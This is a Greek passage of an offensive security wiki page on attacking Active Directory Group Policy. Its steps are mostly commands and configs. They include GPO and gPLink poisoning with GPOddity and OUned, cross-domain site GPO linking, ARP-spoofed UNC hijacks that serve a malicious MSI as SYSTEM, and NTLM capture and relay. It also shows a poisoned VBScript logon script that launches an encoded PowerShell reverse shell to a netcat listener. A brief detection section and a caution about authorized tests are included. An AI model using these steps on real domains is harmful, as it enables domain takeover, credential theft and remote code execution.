Αν η ελεγχόμενη οντότητα ασφαλείας μπορεί να γράψει στο GPC-στόχο (απευθείας ή μέσω **NTLM relay προς LDAP**), αντικαταστήστε το `gPCFileSysPath` με μια διαδρομή UNC που φιλοξενείται από τον εισβολέα. Το [GPOddity](https://github.com/synacktiv/GPOddity) αυτοματοποιεί την αλλαγή LDAP και παρέχει ένα κακόβουλο GPT που περιέχει αρχεία πολιτικής βασισμένα σε λειτουργικές μονάδες ή μια Άμεση εργασία, την οποία το πρόγραμμα-πελάτης Group Policy εκτελεί ως `NT AUTHORITY\SYSTEM`.<sup>[[12]](#references)[[15]](#references)[[16]](#references)</sup>

Ένα ανώνυμο κοινόχρηστο στοιχείο SMB ή ένα κοινόχρηστο στοιχείο που δεν απαιτεί διαπιστευτήρια δεν επαρκεί στα σύγχρονα προγράμματα-πελάτες Windows: το SMB Secure Negotiate απαιτεί απόδειξη ότι ο έλεγχος ταυτότητας ολοκληρώθηκε με επιτυχία, επομένως η κακόβουλη υπηρεσία πρέπει να επαληθεύει την ταυτότητα τομέα, να παράγει το κλειδί περιόδου λειτουργίας SMB και να υπογράφει σωστά τις απαντήσεις της. Στην ενσωματωμένη λειτουργία, διαμορφώστε το GPOddity με έναν ελεγχόμενο λογαριασμό υπολογιστή και το κλειδί υπηρεσίας του και, στη συνέχεια, επιλέξτε ένα ωφέλιμο φορτίο από την πλευρά του υπολογιστή ή του χρήστη στην ενότητα `[COMMANDS]`.<sup>[[15]](#references)[[16]](#references)</sup>

```ini
[SMB]
smb-mode=embedded
smb-machine=SCAPY$
smb-ip=<attacker_ip>
smb-nt=<machine_nt_hash>
smb-share=gpoddity
smb-iface=eth0
```

```bash
python3 gpoddity.py --config config.ini -v
```

**Ειδική περίπτωση GPO χρήστη:** μετά το MS16-072, τα Windows εξακολουθούν να δημιουργούν δύο περιόδους λειτουργίας SMB2 στην **ίδια σύνδεση TCP**: η περίοδος λειτουργίας χρήστη διαβάζει το `GPT.INI` και, στη συνέχεια, η περίοδος λειτουργίας του λογαριασμού υπολογιστή διαβάζει την αποτελεσματική διαμόρφωση, όπως το `ScheduledTasks.xml`. Επομένως, ένας κακόβουλος διακομιστής πρέπει να καταχωρίζει την κατάσταση ελέγχου ταυτότητας, τα κλειδιά περιόδου λειτουργίας και τα κλειδιά υπογραφής ανά `SessionId` SMB2 και όχι μόνο ανά υποδοχή. Το παρακλάδι του Scapy που είναι ενσωματωμένο στο GPOddity/OUned υλοποιεί αυτήν τη λειτουργία μέσω των `SMBStreamSocketMultiplexing` και ενός `SMBServer` που υποστηρίζει πολυπλεξία· διαφορετικά, οι διακομιστές Impacket/Scapy μίας περιόδου λειτουργίας επαναχρησιμοποιούν εσφαλμένα την κατάσταση υπογραφής και αποτυγχάνουν με πολιτικές χρηστών.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="gplink-poisoning-with-ouned"></span>Δηλητηρίαση του `gPLink` με το OUned

Με δικαίωμα `WriteGPLink`, `GenericWrite` ή ισοδύναμο έλεγχο σε μια OU, τοποθεσία ή τομέα, ένας εισβολέας μπορεί να προσθέσει έναν σύνδεσμο του οποίου το DN GPC παρέχεται από διακομιστή LDAP που ελέγχει ο ίδιος. Αυτή η τεχνική παρουσιάστηκε αρχικά από τον Petros Koutroumpis· το [OUned](https://github.com/synacktiv/OUned) αυτοματοποιεί την εγγραφή LDAP και την αλυσίδα κακόβουλου GPC/GPT.<sup>[[13]](#references)[[14]](#references)[[17]](#references)</sup>

```text
[LDAP://cn={7B7D6B23-26F8-4E4B-AF23-F9B9005167F6},cn=policies,cn=system,DC=attacker,DC=corp,DC=com;0]
```

Το θύμα πραγματοποιεί αρχικά έλεγχο ταυτότητας στην κακόβουλη υπηρεσία LDAP και λαμβάνει ένα GPC, του οποίου το `gPCFileSysPath` παραπέμπει στην κακόβουλη υπηρεσία SMB· στη συνέχεια πραγματοποιεί έλεγχο ταυτότητας στο SMB και εφαρμόζει το παρεχόμενο GPT. Επομένως, το OUned χρειάζεται έναν λογαριασμό με LDAP SPN, έναν λογαριασμό υπολογιστή με HOST SPN για SMB (ο ίδιος λογαριασμός υπολογιστή μπορεί να καλύπτει και τα δύο) και επίλυση DNS ή αντίστροφη προώθηση που κατευθύνει τις θύρες 389 και 445 στον υπολογιστή του χειριστή.<sup>[[15]](#references)[[17]](#references)</sup>

```bash
python3 OUned.py --config config.ini -v
```

Ο ενσωματωμένος διακομιστής LDAP Scapy του OUned επικυρώνει Kerberos/SPNEGO με το πραγματικό κλειδί της ελεγχόμενης υπηρεσίας και παρέχει αυθαίρετα δεδομένα GPC από JSON. Το κενό κλειδί JSON αναπαριστά το rootDSE, τα προθέματα `base64:` δηλώνουν δυαδικές τιμές και ο διακομιστής υποστηρίζει προσθήκη/διαγραφή/τροποποίηση/αναζήτηση, καθώς και αναζητήσεις `BASE`, `LEVEL` και `SUBTREE`· μπορεί να διαπραγματευτεί μηδενική προστασία, ακεραιότητα ή εμπιστευτικότητα. Έτσι, η υπηρεσία μπορεί να επαναχρησιμοποιηθεί όταν κάποιο άλλο στοιχείο των Windows ακολουθεί μια αναφορά LDAP που ελέγχεται από εισβολέα, αλλά απαιτεί αυθεντικοποιημένο LDAP.<sup>[[15]](#references)</sup>

Μην υποθέτετε ότι ο συγχρονισμός του κωδικού πρόσβασης ενός λογαριασμού σε έναν εικονικό τομέα αναπαράγει κάθε κλειδί Kerberos: το RC4 παράγεται από τον κωδικό πρόσβασης, ενώ το AES string-to-key χρησιμοποιεί επίσης ένα salt που προκύπτει από το όνομα κεντρικού υπολογιστή/τομέα του principal. Η παροχή του πραγματικού κλειδιού AES του λογαριασμού στο `KerberosSSP` αποφεύγει την επιβολή χρήσης RC4 μέσω μιας ανιχνεύσιμης αλλαγής στο `msDS-SupportedEncryptionTypes` του λογαριασμού υπολογιστή, το οποίο μπορεί να τροποποιήσει ο ίδιος.<sup>[[15]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-pivots"></span>Σημεία ανίχνευσης

Συσχετίστε τις αλλαγές στα `gPCFileSysPath` ή `gPLink` με αλλαγές στην έκδοση GPO και νέα XML για Immediate/Scheduled Task. Διερευνήστε συνδέσμους προς μη αναμενόμενα περιβάλλοντα ονοματοδοσίας, UNC κεντρικούς υπολογιστές εκτός του εγκεκριμένου συνόλου DC/SYSVOL, εγγραφές DNS που ανακατευθύνουν ονόματα λογαριασμών υπολογιστή, εισιτήρια υπηρεσιών LDAP/CIFS για ασυνήθιστους λογαριασμούς υπολογιστή, καθώς και αλλαγές στο `msDS-SupportedEncryptionTypes` που ενεργοποιούν το RC4.<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Σύνδεση GPO τοποθεσίας μεταξύ τομέων από DC θυγατρικού τομέα

Τα αντικείμενα τοποθεσιών AD βρίσκονται στο περιβάλλον ονοματοδοσίας Configuration που είναι κοινό σε όλο το δάσος και όχι σε OU τομέα. Αν ελέγχετε το **SYSTEM σε DC εγγράψιμου θυγατρικού τομέα**, μπορείτε να γράψετε το `gPLink` μιας τοποθεσίας μέσω του τοπικού αντιγράφου Configuration αυτού του DC. Στη συνέχεια, ένα GPO που φιλοξενείται στον θυγατρικό τομέα μπορεί να φτάσει σε υπολογιστές άλλων τομέων που βρίσκονται στην τοποθεσία, συμπεριλαμβανομένου ενός DC του ριζικού τομέα. Αυτό δεν εξαρτάται από την εισαγωγή SID μέσω της σχέσης εμπιστοσύνης. Διαφέρει από την ύπαρξη μιας εκχωρημένης ACE `WriteGPLink` στην τοποθεσία: ένα διακριτικό διαχειριστή θυγατρικού τομέα από μόνο του δεν αποτελεί το απαιτούμενο περιβάλλον ασφαλείας.<sup>[[19]](#references)[[20]](#references)</sup>

Εντοπίστε την τοποθεσία του DC-στόχου με `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> Προετοιμάστε ένα GPO θυγατρικού τομέα με μια ενέργεια **από την πλευρά του υπολογιστή** , όπως την Immediate Task που περιγράφεται [παραπάνω](#abuse-gpo---new-gpoimmediatetask). Το GroupPolicyBackdoor μπορεί να εισαγάγει μια εργασία με φίλτρο ονόματος υπολογιστή, περιορίζοντας τους υπολογιστές της τοποθεσίας στους οποίους εκτελείται.<sup>[[20]](#references)[[22]](#references)</sup> Επιβεβαιώστε ότι ο υπολογιστής-στόχος έχει δικαιώματα **Ανάγνωσης** και **Εφαρμογής πολιτικής ομάδας** στο GPO του θυγατρικού τομέα και μπορεί να αποκτήσει πρόσβαση στο GPC/GPT μέσω LDAP και SMB.<sup>[[20]](#references)[[24]](#references)</sup>

Από ένα κέλυφος που εκτελείται ως SYSTEM **στον θυγατρικό DC**, κατευθύνετε το `New-GPLink` στον ίδιο DC με το `-Server`. Χωρίς αυτήν την παράκαμψη, το cmdlet μπορεί να επικοινωνήσει με διαφορετικό DC, όπου το τοπικό SID SYSTEM του θυγατρικού DC δεν παρέχει δικαιώματα εγγραφής στην τοποθεσία. Καθορίστε το `-Domain`, ώστε το cmdlet να εντοπίσει το GPO στον θυγατρικό τομέα.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Περιμένετε την αναπαραγωγή του διαμερίσματος Configuration και την ανανέωση πολιτικής και, στη συνέχεια, επαληθεύστε την **πολιτική που προκύπτει στον DC-στόχο**, όχι μόνο την τιμή `gPLink`. Η διαδρομή αποτυγχάνει αν ο στόχος δεν μπορεί να αποκτήσει πρόσβαση στο GPO του θυγατρικού τομέα ή αποκλειστεί από το φιλτράρισμα. Για το πλαίσιο των ορίων εμπιστοσύνης, δείτε την [κλιμάκωση προνομίων σε δάσος](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + κατάληψη διαδρομής UNC (ARP spoofing)

Το `WriteGPLink` σε OU/τομέα σάς επιτρέπει να τροποποιήσετε το χαρακτηριστικό `gPLink` του κοντέινερ-στόχου και να **επιβάλετε την εφαρμογή ενός υπάρχοντος GPO** , χωρίς να επεξεργαστείτε το ίδιο το GPO. Αυτό γίνεται ενδιαφέρον όταν το συνδεδεμένο GPO αναφέρεται ήδη σε απομακρυσμένο περιεχόμενο μέσω **διαδρομών UNC** (`\\HOST\share\...`), επειδή οι πιστοποιημένοι χρήστες μπορούν να διαβάσουν το **SYSVOL** και να αναζητήσουν εκτός σύνδεσης πολιτικές που μπορούν να επαναχρησιμοποιηθούν.<sup>[[11]](#references)</sup>

Ροή εργασιών υψηλού επιπέδου:

1. Χρησιμοποιήστε το BloodHound για να εντοπίσετε μια ταυτότητα με `WriteGPLink` σε ένα OU και να απαριθμήσετε τους υπολογιστές/χρήστες μέσα σε αυτό το OU.
2. Κλωνοποιήστε το `SYSVOL` μόνο για ανάγνωση και αναλύστε τα GPO αναζητώντας **εγκατάσταση λογισμικού**, **αντιστοιχίσεις μονάδων δίσκου** (`Drives.xml`) και **σενάρια σύνδεσης/εκκίνησης** που αναφέρονται σε διαδρομές UNC.
3. Προτιμήστε πολιτικές που δείχνουν σε ένα **άμεσο όνομα κεντρικού υπολογιστή** (για παράδειγμα `\\DC02\share\pkg.msi`) αντί για διαδρομές DFS/χώρου ονομάτων τομέα, επειδή οι διαδρομές βάσει ονόματος κεντρικού υπολογιστή ανακατευθύνονται ευκολότερα με πλαστογράφηση L2.
4. Προσθέστε το GUID του επιλεγμένου GPO στο `gPLink` του OU-στόχου, ώστε το θύμα να επεξεργαστεί αυτήν την ήδη υπάρχουσα πολιτική.
5. Στο ίδιο τμήμα δικτύου εκπομπής, πλαστογραφήστε το ARP του κεντρικού υπολογιστή UNC και αντιστοιχίστε την IP του τοπικά (`ip addr add <target_ip>/32 dev <iface>`) ώστε η κίνηση SMB του θύματος να φτάνει στον δικό σας κεντρικό υπολογιστή.
6. Παρέχετε την αναμενόμενη διαδρομή/όνομα αρχείου από έναν διακομιστή SMB του εισβολέα (για παράδειγμα `smbserver.py`) και περιμένετε την κανονική επεξεργασία πολιτικής.

Παράδειγμα συλλογής `SYSVOL` και συσχέτισης GPO:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Συνδέστε το υπάρχον GPO στο OU-στόχο:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Κατάληψη UNC εγκατάστασης λογισμικού -> SYSTEM

Αν το συνδεδεμένο GPO αναπτύσσει ένα MSI από διαδρομή UNC, ο υπολογιστής-πελάτης θα το ανακτήσει κατά την **εκκίνηση του υπολογιστή** και θα το εγκαταστήσει ως **`NT AUTHORITY\SYSTEM`**. Με πλαστογράφηση του αναφερόμενου κεντρικού υπολογιστή και παροχή ενός κακόβουλου MSI στην **ίδια κοινόχρηστη διαδρομή/διαδρομή/όνομα**, μπορείτε να μετατρέψετε το `WriteGPLink` σε εκτέλεση κώδικα SYSTEM **χωρίς τροποποίηση του SYSVOL**.

Σημαντικοί περιορισμοί:

- **Ο χρονισμός έχει σημασία**: ο νέος σύνδεσμος γίνεται αντιληπτός κατά την ανανέωση πολιτικής (συνήθως περίπου 90 λεπτά), αλλά η **Εγκατάσταση λογισμικού** ενεργοποιείται συνήθως κατά την **επανεκκίνηση**.
- Το Windows Installer συνήθως παρακολουθεί την ανάπτυξη χρησιμοποιώντας το **`ProductCode`** του πακέτου. Αν το προϊόν είναι ήδη εγκατεστημένο, η ανάπτυξη μπορεί να παραλειφθεί.
- Για να αποφύγετε την απόρριψη από το πρόγραμμα εγκατάστασης, τροποποιήστε το κακόβουλο MSI ώστε τα **`ProductCode`** και **`PackageCode`** να ταιριάζουν με το νόμιμο πακέτο που αναμένει το GPO.
- Παλαιά αρχεία διαφημίσεων `.aas` ενδέχεται να παραμένουν στο `SYSVOL`, επομένως επιβεβαιώστε ότι η ανάπτυξη εξακολουθεί να φαίνεται ενεργή προτού βασιστείτε σε αυτήν.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Κατάληψη UNC αντιστοίχισης μονάδας δίσκου -> υποκλοπή NTLM / αναμετάδοση WebDAV

Οι αντιστοιχίσεις μονάδων δίσκου GPP στο `Drives.xml` κάνουν τους χρήστες να πιστοποιούνται στην καθορισμένη διαδρομή UNC κατά τη σύνδεση ή την επανασύνδεση. Αν πλαστογραφήσετε τον αναφερόμενο κεντρικό υπολογιστή, μπορείτε να υποκλέψετε **NetNTLMv2**. Αν προκαλέσετε σκόπιμα αποτυχία του SMB, τα Windows ενδέχεται να επαναλάβουν την προσπάθεια μέσω **WebDAV**, στέλνοντας **NTLM μέσω HTTP**, κάτι που προσφέρει πολύ μεγαλύτερη ευελιξία για αναμεταδόσεις προς **LDAP(S)**, **AD CS** ή **SMB**.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Παραβίαση UNC διαδρομής σε σενάριο σύνδεσης/εκκίνησης

Το ίδιο μοτίβο ισχύει για σενάρια που φιλοξενούνται σε UNC και εντοπίζονται στο `SYSVOL`:

- Τα **σενάρια σύνδεσης** εκτελούνται συνήθως στο πλαίσιο του **χρήστη** .
- Τα **σενάρια εκκίνησης** εκτελούνται συνήθως στο πλαίσιο του **υπολογιστή / SYSTEM** .

Αν η διαδρομή του σεναρίου δείχνει σε ένα όνομα κεντρικού υπολογιστή που μπορεί να πλαστογραφηθεί, ανακατευθύνετε τον κεντρικό υπολογιστή UNC και διαθέστε αντικατασταμένο περιεχόμενο σεναρίου από την αναμενόμενη θέση.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>Δηλητηρίαση σεναρίων σύνδεσης SYSVOL/NETLOGON

Οι εγγράψιμες διαδρομές κάτω από τα `\\<dc>\SYSVOL\<domain>\scripts\` ή `\\<dc>\NETLOGON\` επιτρέπουν την αλλοίωση σεναρίων σύνδεσης που εκτελούνται κατά τη σύνδεση χρηστών μέσω GPO. Αυτό επιτρέπει την εκτέλεση κώδικα στο πλαίσιο ασφαλείας των χρηστών που συνδέονται.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Εντοπισμός σεναρίων σύνδεσης
- Εξετάστε τα χαρακτηριστικά χρηστών για να εντοπίσετε ένα διαμορφωμένο σενάριο σύνδεσης:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Εξερευνήστε τα κοινόχρηστα στοιχεία του τομέα για να εντοπίσετε συντομεύσεις ή αναφορές σε σενάρια:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Αναλύστε τα αρχεία `.lnk` για να βρείτε στόχους που δείχνουν στο SYSVOL/NETLOGON (χρήσιμο τέχνασμα για DFIR και για εισβολείς χωρίς άμεση πρόσβαση σε GPO):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- Το BloodHound εμφανίζει το χαρακτηριστικό σεναρίου σύνδεσης `scriptPath` του αντικειμένου χρήστη, όταν υπάρχει. Τα σενάρια σύνδεσης που έχουν διαμορφωθεί μέσω GPO αποτελούν ξεχωριστή αναφορά πολιτικής, επομένως εξετάστε και το σχετικό GPO.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Επαληθεύστε την πρόσβαση εγγραφής (μην εμπιστεύεστε τις λίστες κοινόχρηστων στοιχείων)
Τα αυτοματοποιημένα εργαλεία ενδέχεται να εμφανίζουν το SYSVOL/NETLOGON ως μόνο για ανάγνωση, ακόμη κι όταν το συγκεκριμένο σενάριο έχει διαφορετική ACL NTFS. Ξεκινήστε με επιθεώρηση μόνο για ανάγνωση του αρχείου και του γονικού καταλόγου του· οι αντίστοιχες ACE Allow παραμένουν υποψήφιες, καθώς σημαντικό ρόλο παίζουν η πραγματική πρόσβαση SMB και NTFS, οι ACE Deny και το τρέχον διακριτικό:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Μια εξουσιοδοτημένη δοκιμή εγγραφής πρέπει να αφορά συγκεκριμένο στόχο και να είναι αναστρέψιμη, με δημιουργία αντιγράφου ασφαλείας και επαναφορά του αρχικού σεναρίου. Μην αντικαθιστάτε ένα λειτουργικό σενάριο σύνδεσης απλώς για να δοκιμάσετε την πρόσβαση· μια επιτυχής εγγραφή μπορεί να εκτελεστεί κατά την επόμενη σύνδεση χρήστη.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>Δηλητηρίαση σεναρίου σύνδεσης VBScript για RCE
Προσθέστε στο τέλος μια εντολή που εκκινεί ένα αντίστροφο κέλυφος PowerShell (δημιουργήστε το από το revshells.com) και διατηρήστε την αρχική λογική, ώστε να μην διαταραχθεί η επιχειρησιακή λειτουργία:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Ακούστε στον κεντρικό υπολογιστή σας και περιμένετε την επόμενη διαδραστική σύνδεση:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Η εκτέλεση γίνεται με το διακριτικό του χρήστη που συνδέεται (όχι με SYSTEM). Το πεδίο εφαρμογής ορίζεται από τη σύνδεση GPO (OU, τοποθεσία, τομέας) που εφαρμόζει αυτό το σενάριο.
- Μετά τη χρήση, επαναφέρετε το αρχικό περιεχόμενο και τις χρονικές σημάνσεις.


## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Κατάχρηση ACL/ACE του Active Directory](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Προνομιούχοι λογαριασμοί και δικαιώματα διακριτικών](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – Η ενημέρωση διαδρομών επίθεσης ACL](https://wald0.com/?p=112)
- [4] [Απαρίθμηση ActiveDirectoryRights - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Κλιμάκωση προνομίων με ACL στο Active Directory](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Σάρωση για προνόμια και προνομιούχους λογαριασμούς στο Active Directory](https://adsecurity.org/?p=3658)
- [7] [Κατασκευαστής ActiveDirectoryAccessRule - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – Λειτουργίες χαρακτηριστικών AD/UAC από Linux](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (συμμετοχή σε ομάδα)](https://www.samba.org/)
- [10] [HTB Puppy: κατάχρηση ACL AD, παραβίαση Argon2 του KeePassXC και αποκρυπτογράφηση DPAPI έως διαχειριστή DC](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - Σαρώστε το ARP και ανακαλύψτε: Υφαρπαγή διαδρομών UNC GPO για εκτέλεση κώδικα και αναμετάδοση NTLM](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: εκμετάλλευση GPO του Active Directory μέσω αναμετάδοσης NTLM και άλλα](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU για γέλια; - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: εκμετάλλευση κρυφών διανυσμάτων επίθεσης ACL σε οργανωτικές μονάδες του Active Directory](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Προσομοίωση νόμιμων υπηρεσιών Active Directory στο δίκτυο: η περίπτωση εκμετάλλευσης GPO](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — Μετακίνηση μεταξύ OU και κατάχρηση κληρονομημένων ACL](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [Το φίλτρο SID ως όριο ασφαλείας μεταξύ τομέων; (Μέρος 4) - Επίθεση μέσω GPO σε τοποθεσία](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Αθέατη τοποθεσία: απαρίθμηση και επίθεση σε τοποθεσίες Active Directory](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [Κερκόπορτα Group Policy](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Εμβέλεια Group Policy στα Windows - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
